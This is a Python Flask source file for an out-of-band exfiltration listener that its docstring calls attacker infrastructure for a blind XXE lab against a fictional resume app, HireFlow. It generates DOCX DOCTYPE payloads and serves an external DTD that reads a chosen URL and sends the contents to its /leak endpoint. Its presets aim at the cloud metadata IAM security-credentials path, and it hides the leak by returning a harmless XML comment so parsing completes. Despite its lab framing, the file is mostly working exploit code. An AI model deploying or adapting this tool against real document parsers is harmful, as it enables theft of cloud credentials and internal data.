#!/usr/bin/env python3
"""HireFlow OOB canary for the blind XXE lab.

This service is attacker infrastructure, not part of HireFlow. It provides:

* a unique callback token
* an external DTD that reads a target URL and forwards it back
* a leak inbox and small web console

The DTD intentionally returns a valid XML comment to the parser. That lets the
malicious DOCX finish parsing after the out-of-band request has already been
recorded, so the product still shows a normal screening result.
"""

import os
import secrets
import threading
import urllib.parse
from collections import OrderedDict
from datetime import datetime, timezone
from xml.sax.saxutils import quoteattr

from flask import Flask, abort, jsonify, redirect, render_template_string, request, url_for

INTERNAL_BASE = os.environ.get("CANARY_INTERNAL_BASE", "http://canary:9000").rstrip("/")
DEFAULT_IMDS_BASE = os.environ.get(
    "DEFAULT_IMDS_BASE", "http://169.254.169.254"
).rstrip("/")

app = Flask(__name__)
app.jinja_env.autoescape = True

TOKENS = OrderedDict()
TOKEN_LOCK = threading.Lock()


def utc_now():
    return datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")


def normalize_target(target):
    target = (target or "").strip()
    if not target:
        return ""
    if len(target) > 2048:
        raise ValueError("Target URL is too long.")
    if any(character in target for character in "\"'<> \t\r\n"):
        raise ValueError("Target URL contains an unsupported character.")
    parsed = urllib.parse.urlparse(target)
    if parsed.scheme not in {"http", "https"} or not parsed.netloc:
        raise ValueError("Target must be an absolute http(s) URL.")
    return target


def token_payload(token):
    return {
        "ok": True,
        "token": token["id"],
        "label": token["label"],
        "target": token["target"],
        "created_at": token["created_at"],
        "dtd_url": f"{INTERNAL_BASE}/dtd/{token['id']}",
        "ping_url": f"{INTERNAL_BASE}/ping/{token['id']}",
        "leak_url": f"{INTERNAL_BASE}/leak/{token['id']}",
        "payload": (
            "<!DOCTYPE w:document [\n"
            f'  <!ENTITY % dtd SYSTEM "{INTERNAL_BASE}/dtd/{token["id"]}">\n'
            "  %dtd;\n"
            "]>"
        ),
    }


def create_token(label, target):
    label = (label or "").strip()[:80] or "Untitled token"
    target = normalize_target(target)
    token = {
        "id": secrets.token_hex(8),
        "label": label,
        "target": target,
        "created_at": utc_now(),
        "hits": [],
    }
    with TOKEN_LOCK:
        TOKENS[token["id"]] = token
    app.logger.info("Created canary token %s (%s)", token["id"], label)
    return token


def get_token(token_id):
    with TOKEN_LOCK:
        return TOKENS.get(token_id)


def tokens_snapshot():
    with TOKEN_LOCK:
        return list(reversed(list(TOKENS.values())))


def record_hit(token_id, kind, decoded="", raw=""):
    hit = {
        "kind": kind,
        "at": utc_now(),
        "source": request.remote_addr or "",
        "user_agent": (request.headers.get("User-Agent") or "")[:240],
        "decoded": decoded,
        "raw": raw[:4096],
    }
    with TOKEN_LOCK:
        token = TOKENS.get(token_id)
        if token is None:
            return None
        token["hits"].append(hit)
    app.logger.info("Canary hit %s for token %s", kind, token_id)
    return hit


def raw_query_param(name):
    """Read a query parameter without turning '+' into a space.

    libxml2 may leave '+' unencoded when it substitutes an entity into a URL.
    Flask's normal request.args parser uses form-style decoding, which would
    corrupt a synthetic session token containing '+'. This parser preserves it.
    """

    raw = request.query_string.decode("utf-8", "replace")
    for part in raw.split("&"):
        key, _, value = part.partition("=")
        if key == name:
            return urllib.parse.unquote(value)
    return ""


CONSOLE_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>HireFlow OOB Canary</title>
  <style>
    :root { --bg:#070b14; --panel:#0d1422; --line:#1b2740; --ink:#e7edf8; --muted:#8190ab; --green:#4ade80; --cyan:#5bd7ff; --amber:#fbbf24; --red:#fb7185; }
    * { box-sizing:border-box; }
    body { margin:0; background:radial-gradient(900px 500px at 85% -10%, rgba(53,91,255,.18), transparent 60%), var(--bg); color:var(--ink); font-family:"Segoe UI", system-ui, sans-serif; }
    a { color:inherit; text-decoration:none; }
    .wrap { width:min(1080px, calc(100% - 40px)); margin:0 auto; padding:34px 0 70px; }
    .top { display:flex; align-items:center; justify-content:space-between; gap:20px; margin-bottom:30px; }
    .brand { display:flex; align-items:center; gap:10px; font-size:18px; font-weight:750; letter-spacing:-.03em; }
    .brand-mark { display:grid; place-items:center; width:32px; height:32px; border:1px solid #2a3a5e; border-radius:9px; background:#0e1830; color:var(--cyan); font-size:14px; }
    .brand span:last-child { color:var(--muted); font-size:11px; font-weight:500; }
    .status { display:inline-flex; align-items:center; gap:7px; padding:6px 10px; border:1px solid #1d3b32; border-radius:999px; background:#0b1c17; color:var(--green); font-size:10px; font-weight:650; }
    .status i { width:5px; height:5px; border-radius:999px; background:var(--green); }
    h1 { margin:0 0 8px; font-size:30px; letter-spacing:-.045em; }
    .lede { max-width:720px; margin:0 0 24px; color:var(--muted); font-size:13px; line-height:1.65; }
    .notice { padding:12px 14px; margin-bottom:20px; border:1px solid #3a2c14; border-radius:10px; background:#1b150b; color:#f4cf86; font-size:11px; line-height:1.55; }
    .grid { display:grid; grid-template-columns:360px minmax(0,1fr); gap:16px; align-items:start; }
    .panel { border:1px solid var(--line); border-radius:14px; background:var(--panel); overflow:hidden; }
    .panel-head { padding:16px 18px 0; }
    .panel-head h2 { margin:0; font-size:13px; }
    .panel-head p { margin:4px 0 0; color:var(--muted); font-size:10px; line-height:1.5; }
    form { padding:14px 18px 18px; }
    label { display:block; margin-bottom:11px; color:var(--muted); font-size:9px; font-weight:700; letter-spacing:.08em; text-transform:uppercase; }
    input { width:100%; height:38px; margin-top:5px; padding:0 10px; border:1px solid #26354f; border-radius:8px; background:#080e1a; color:var(--ink); font-size:11px; outline:none; }
    input:focus { border-color:#3e64ff; box-shadow:0 0 0 3px rgba(62,100,255,.14); }
    button { display:inline-flex; align-items:center; justify-content:center; width:100%; height:38px; border:0; border-radius:8px; background:linear-gradient(135deg,#3e64ff,#2f5bff); color:#fff; font-size:11px; font-weight:700; cursor:pointer; }
    .preset { margin:10px 0 0; padding:10px; border:1px dashed #26354f; border-radius:8px; color:var(--muted); font-size:9.5px; line-height:1.55; }
    .preset code { color:#a8bcff; font-family:ui-monospace, Consolas, monospace; }
    .tokens { padding:8px 10px 12px; }
    .token-row { display:flex; align-items:center; gap:10px; padding:11px 10px; border-bottom:1px solid #141e31; }
    .token-row:last-child { border-bottom:0; }
    .token-row:hover { background:#101a2d; }
    .token-row div { min-width:0; flex:1; }
    .token-row strong { display:block; font-size:11px; }
    .token-row span:not(.hits) { display:block; margin-top:2px; overflow:hidden; color:var(--muted); font-size:9px; text-overflow:ellipsis; white-space:nowrap; }
    .hits { padding:3px 7px; border-radius:999px; background:#12241c; color:var(--green); font-size:9px; font-weight:700; white-space:nowrap; }
    .empty { padding:28px 18px; color:var(--muted); font-size:11px; line-height:1.6; }
    .foot { margin-top:26px; color:#53617a; font-size:9.5px; line-height:1.6; }
    @media (max-width:900px) { .grid { grid-template-columns:1fr; } }
  </style>
</head>
<body>
  <div class="wrap">
    <div class="top">
      <div class="brand">
        <span class="brand-mark">◈</span>
        <span>HireFlow OOB Canary<br><span>attacker listener · not part of the product</span></span>
      </div>
      <span class="status"><i></i> listening</span>
    </div>

    <h1>Out-of-band callback console</h1>
    <p class="lede">
      Create a token, point a DOCX external entity or DTD at the callback URL, and
      watch HireFlow's document importer make the request. The listener decodes
      the leaked value and shows it here.
    </p>
    <div class="notice">
      This console is lab infrastructure. The actual target is the HireFlow app on
      port 8081. Do not expose this listener to the public internet.
    </div>

    {% if error %}<div class="notice">{{ error }}</div>{% endif %}

    <div class="grid">
      <section class="panel">
        <div class="panel-head">
          <h2>Create a token</h2>
          <p>Target is the URL the external DTD should read.</p>
        </div>
        <form method="post" action="/tokens">
          <label>Label
            <input name="label" placeholder="IMDS role discovery" maxlength="80" />
          </label>
          <label>Target URL
            <input name="target" value="{{ default_target }}" placeholder="http://169.254.169.254/latest/meta-data/iam/security-credentials/" />
          </label>
          <button type="submit">Create DTD token</button>
          <div class="preset">
            Known presets:<br>
            <code>{{ imds_base }}/latest/meta-data/iam/security-credentials/</code><br>
            <code>{{ imds_base }}/latest/meta-data/iam/security-credentials/resume-renderer-role</code>
          </div>
        </form>
      </section>

      <section class="panel">
        <div class="panel-head">
          <h2>Tokens</h2>
          <p>Newest first. Open a token to see its DTD and decoded hits.</p>
        </div>
        {% if tokens %}
          <div class="tokens">
            {% for token in tokens %}
              <a class="token-row" href="/tokens/{{ token.id }}">
                <div>
                  <strong>{{ token.label }}</strong>
                  <span>{{ token.target or 'Ping-only token' }}</span>
                </div>
                <span class="hits">{{ token.hits|length }} hit{{ '' if token.hits|length == 1 else 's' }}</span>
              </a>
            {% endfor %}
          </div>
        {% else %}
          <div class="empty">No tokens yet. Create one to get a DTD callback URL.</div>
        {% endif %}
      </section>
    </div>

    <p class="foot">
      API: <code>POST /api/tokens</code> · <code>GET /api/hits/&lt;token&gt;</code> ·
      DTD: <code>GET /dtd/&lt;token&gt;</code> · Leak: <code>GET /leak/&lt;token&gt;?d=...</code>
    </p>
  </div>
</body>
</html>
"""

TOKEN_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <meta http-equiv="refresh" content="4" />
  <title>{{ token.label }} · HireFlow OOB Canary</title>
  <style>
    :root { --bg:#070b14; --panel:#0d1422; --line:#1b2740; --ink:#e7edf8; --muted:#8190ab; --green:#4ade80; --cyan:#5bd7ff; --amber:#fbbf24; --red:#fb7185; }
    * { box-sizing:border-box; }
    body { margin:0; background:radial-gradient(900px 500px at 85% -10%, rgba(53,91,255,.16), transparent 60%), var(--bg); color:var(--ink); font-family:"Segoe UI", system-ui, sans-serif; }
    a { color:inherit; text-decoration:none; }
    .wrap { width:min(1080px, calc(100% - 40px)); margin:0 auto; padding:34px 0 70px; }
    .back { display:inline-block; margin-bottom:20px; color:var(--muted); font-size:11px; }
    .back:hover { color:var(--ink); }
    .top { display:flex; align-items:flex-start; justify-content:space-between; gap:20px; margin-bottom:20px; }
    h1 { margin:0 0 5px; font-size:27px; letter-spacing:-.04em; }
    .sub { color:var(--muted); font-size:11px; line-height:1.55; word-break:break-all; }
    .pill { display:inline-flex; align-items:center; gap:6px; padding:5px 9px; border:1px solid #1d3b32; border-radius:999px; background:#0b1c17; color:var(--green); font-size:9px; font-weight:700; white-space:nowrap; }
    .pill i { width:5px; height:5px; border-radius:999px; background:var(--green); }
    .grid { display:grid; grid-template-columns:minmax(0,1fr) 330px; gap:16px; align-items:start; }
    .panel { border:1px solid var(--line); border-radius:14px; background:var(--panel); overflow:hidden; }
    .panel-head { padding:16px 18px 0; }
    .panel-head h2 { margin:0; font-size:13px; }
    .panel-head p { margin:4px 0 0; color:var(--muted); font-size:10px; line-height:1.5; }
    .body { padding:14px 18px 18px; }
    .code { position:relative; padding:10px 12px; border:1px solid #26354f; border-radius:8px; background:#080e1a; color:#a8bcff; font-family:ui-monospace, Consolas, monospace; font-size:10.5px; line-height:1.55; overflow-wrap:anywhere; }
    .code + .code { margin-top:8px; }
    .label { margin:14px 0 6px; color:var(--muted); font-size:9px; font-weight:700; letter-spacing:.08em; text-transform:uppercase; }
    .hint { margin-top:12px; color:var(--muted); font-size:10px; line-height:1.6; }
    .hit { padding:14px 18px; border-bottom:1px solid #141e31; }
    .hit:last-child { border-bottom:0; }
    .hit-head { display:flex; align-items:center; gap:8px; margin-bottom:7px; }
    .kind { padding:3px 7px; border-radius:999px; font-size:8.5px; font-weight:750; text-transform:uppercase; letter-spacing:.06em; }
    .kind-dtd { background:#13203a; color:var(--cyan); }
    .kind-ping { background:#13241c; color:var(--green); }
    .kind-leak { background:#2a1c12; color:var(--amber); }
    .hit-meta { color:var(--muted); font-size:9px; }
    pre { margin:8px 0 0; padding:10px 12px; border:1px solid #1f2c45; border-radius:8px; background:#080e1a; color:#dbe6ff; font-family:ui-monospace, Consolas, monospace; font-size:10px; line-height:1.55; white-space:pre-wrap; overflow-wrap:anywhere; }
    .empty { padding:30px 18px; color:var(--muted); font-size:11px; line-height:1.6; }
    .foot { margin-top:24px; color:#53617a; font-size:9.5px; }
    @media (max-width:900px) { .grid { grid-template-columns:1fr; } }
  </style>
</head>
<body>
  <div class="wrap">
    <a class="back" href="/">← all tokens</a>
    <div class="top">
      <div>
        <h1>{{ token.label }}</h1>
        <div class="sub">Created {{ token.created_at }} · {{ token.hits|length }} hit{{ '' if token.hits|length == 1 else 's' }}</div>
      </div>
      <span class="pill"><i></i> auto-refresh</span>
    </div>

    <div class="grid">
      <section class="panel">
        <div class="panel-head">
          <h2>Callback</h2>
          <p>Put the DTD URL in the DOCX internal subset.</p>
        </div>
        <div class="body">
          <div class="label">DTD URL (inside Docker network)</div>
          <div class="code">{{ dtd_url }}</div>

          <div class="label">Ping URL (inside Docker network)</div>
          <div class="code">{{ ping_url }}</div>

          <div class="label">Payload snippet</div>
          <div class="code">{{ payload }}</div>

          <div class="hint">
            Build a DOCX whose <code>word/document.xml</code> begins with this
            DTD, then upload it to HireFlow. The DTD target is:
            <br><span class="code">{{ token.target or 'No target (ping only)' }}</span>
          </div>
          <div class="hint">
            Host preview: <a href="{{ host_dtd_url }}">{{ host_dtd_url }}</a>
          </div>
        </div>
      </section>

      <section class="panel">
        <div class="panel-head">
          <h2>Hits</h2>
          <p>Decoded callback data appears below.</p>
        </div>
        {% if token.hits %}
          {% for hit in token.hits|reverse %}
            <div class="hit">
              <div class="hit-head">
                <span class="kind kind-{{ hit.kind }}">{{ hit.kind }}</span>
                <span class="hit-meta">{{ hit.at }} · {{ hit.source }}</span>
              </div>
              {% if hit.decoded %}
                <pre>{{ hit.decoded }}</pre>
              {% else %}
                <pre>(empty)</pre>
              {% endif %}
              {% if hit.user_agent %}<div class="hit-meta" style="margin-top:6px">{{ hit.user_agent }}</div>{% endif %}
            </div>
          {% endfor %}
        {% else %}
          <div class="empty">
            Waiting for a callback. The page refreshes every four seconds.
          </div>
        {% endif %}
      </section>
    </div>

    <p class="foot">
      The DTD returns an XML comment after recording the hit so the importer can
      finish parsing the document. This is why the product still shows a normal
      screening result after the leak.
    </p>
  </div>
</body>
</html>
"""


@app.get("/")
def console():
    return render_template_string(
        CONSOLE_HTML,
        tokens=tokens_snapshot(),
        error=request.args.get("error", ""),
        default_target=f"{DEFAULT_IMDS_BASE}/latest/meta-data/iam/security-credentials/",
        imds_base=DEFAULT_IMDS_BASE,
    )


@app.post("/tokens")
def create_token_form():
    try:
        token = create_token(
            request.form.get("label", ""),
            request.form.get("target", ""),
        )
    except ValueError as error:
        return redirect(url_for("console", error=str(error)))
    return redirect(url_for("token_detail", token_id=token["id"]))


@app.get("/tokens/<token_id>")
def token_detail(token_id):
    token = get_token(token_id)
    if token is None:
        abort(404)
    response = render_template_string(
        TOKEN_HTML,
        token=token,
        dtd_url=f"{INTERNAL_BASE}/dtd/{token_id}",
        ping_url=f"{INTERNAL_BASE}/ping/{token_id}",
        host_dtd_url=url_for("serve_dtd", token_id=token_id, _external=True),
        payload=(
            "<!DOCTYPE w:document [\n"
            f'  <!ENTITY % dtd SYSTEM "{INTERNAL_BASE}/dtd/{token_id}">\n'
            "  %dtd;\n"
            "]>"
        ),
    )
    response.headers["Cache-Control"] = "no-store"
    return response


@app.post("/api/tokens")
def api_create_token():
    data = request.get_json(silent=True) or {}
    try:
        token = create_token(data.get("label", ""), data.get("target", ""))
    except ValueError as error:
        return jsonify({"ok": False, "error": str(error)}), 400
    return jsonify(token_payload(token)), 201


@app.get("/api/tokens")
def api_tokens():
    return jsonify(
        {
            "ok": True,
            "tokens": [
                {
                    "token": token["id"],
                    "label": token["label"],
                    "target": token["target"],
                    "created_at": token["created_at"],
                    "hits": len(token["hits"]),
                }
                for token in tokens_snapshot()
            ],
        }
    )


@app.get("/api/hits/<token_id>")
def api_hits(token_id):
    token = get_token(token_id)
    if token is None:
        return jsonify({"ok": False, "error": "Unknown token."}), 404
    with TOKEN_LOCK:
        hits = list(token["hits"])
    return jsonify(
        {
            "ok": True,
            "token": {
                "token": token["id"],
                "label": token["label"],
                "target": token["target"],
                "created_at": token["created_at"],
            },
            "hits": hits,
        }
    )


@app.get("/dtd/<token_id>")
def serve_dtd(token_id):
    token = get_token(token_id)
    if token is None or not token["target"]:
        abort(404)
    record_hit(token_id, "dtd", token["target"])
    target_literal = quoteattr(token["target"])
    body = (
        f"<!ENTITY % file SYSTEM {target_literal}>\n"
        f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \''
        f"{INTERNAL_BASE}/leak/{token_id}?d=%file;'>\">\n"
        "%eval;\n"
        "%exfil;\n"
    )
    response = app.response_class(body, mimetype="application/xml")
    response.headers["Cache-Control"] = "no-store"
    return response


@app.get("/ping/<token_id>")
def ping(token_id):
    token = get_token(token_id)
    if token is None:
        abort(404)
    record_hit(token_id, "ping")
    response = app.response_class("hireflow-canary-ok", mimetype="text/plain")
    response.headers["Cache-Control"] = "no-store"
    return response


@app.get("/leak/<token_id>")
def leak(token_id):
    token = get_token(token_id)
    if token is None:
        abort(404)
    decoded = raw_query_param("d")
    if not decoded:
        decoded = request.args.get("d", "")
    raw = request.query_string.decode("utf-8", "replace")
    record_hit(token_id, "leak", decoded=decoded, raw=raw)
    response = app.response_class(
        "<!-- hireflow-canary -->",
        mimetype="application/xml",
    )
    response.headers["Cache-Control"] = "no-store"
    return response


@app.get("/healthz")
def healthz():
    return jsonify(
        {
            "ok": True,
            "service": "hireflow-canary",
            "internal_base": INTERNAL_BASE,
            "default_imds_base": DEFAULT_IMDS_BASE,
        }
    )


@app.errorhandler(404)
def not_found(_error):
    if request.path.startswith("/api/"):
        return jsonify({"ok": False, "error": "Not found."}), 404
    return "Not found.", 404


if __name__ == "__main__":
    app.run(
        host="0.0.0.0",
        port=int(os.environ.get("CANARY_PORT", "9000")),
        debug=False,
    )
